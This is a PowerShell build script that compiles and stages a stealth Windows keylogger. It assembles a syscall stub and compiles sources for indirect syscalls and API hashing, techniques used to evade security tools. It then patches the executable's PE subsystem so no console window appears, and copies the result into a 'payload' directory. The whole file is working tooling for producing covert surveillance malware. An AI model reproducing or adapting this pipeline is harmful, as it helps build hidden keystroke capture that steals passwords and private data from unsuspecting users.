param(
    [ValidateSet("Release","Debug")]
    [string]$Mode = "Release"
)
# Rebuilds Stealth-Keylogger (C++ WinAPI keylogger, upstream 28Zaaky/Stealth-Keylogger)
# with the bundled zig toolchain (clang), then deploys stealthkeylogger\payload\.
# Release flips the PE subsystem CONSOLE->WINDOWS so there is no console window.
$ErrorActionPreference = 'Stop'
$root = 'C:\ADMIN\stealthkeylogger'
$src  = "$root\src"
$zig  = 'C:\ADMIN\tools\zig\zig.exe'

if (-not (Test-Path $zig)) { throw "zig missing: $zig" }
$out = Join-Path $src ('build-' + $Mode)
New-Item -ItemType Directory -Path $out -Force | Out-Null

Write-Host '[1/3] assemble syscall stub ...'
& $zig c++ -c "$src\dosyscall.S" -o "$out\dosyscall.o"
if ($LASTEXITCODE -ne 0) { throw 'dosyscall.S assembly failed' }

Write-Host "[2/3] compile ($Mode) ..."
$exe = Join-Path $out $(if ($Mode -eq 'Release') { 'keylogger.exe' } else { 'keylogger_debug.exe' })
& $zig c++ '-std=c++17' -O2 "$src\main.cpp" "$src\IndirectSyscalls.cpp" "$src\APIHashing.cpp" "$out\dosyscall.o" ('-o' + $exe)
if ($LASTEXITCODE -ne 0) { throw 'compile failed' }

Write-Host '[3/3] deploy ...'
if ($Mode -eq 'Release') {
    # flip PE subsystem: CONSOLE(3) -> WINDOWS(2), same effect as g++ -mwindows
    $b = [IO.File]::ReadAllBytes($exe)
    $peOff   = [BitConverter]::ToInt32($b, 0x3C)
    $optStart = $peOff + 0x18
    $magic  = [BitConverter]::ToUInt16($b, $optStart)
    $subOff = $peOff + 0x5C   # PE+0x5C: Subsystem (zig COFF layout)
    if ([BitConverter]::ToUInt16($b, $subOff) -ne 3) { throw "unexpected subsystem value" }
    $b[$subOff]   = 2; $b[$subOff+1] = 0
    [IO.File]::WriteAllBytes($exe, $b)
}

Copy-Item $exe "$root\payload\$(Split-Path $exe -Leaf)" -Force
$fi = Get-Item "$root\payload\$(Split-Path $exe -Leaf)"
Write-Host ('DONE -> ' + $fi.FullName + '  (' + [math]::Round($fi.Length/1KB,1) + ' KB)')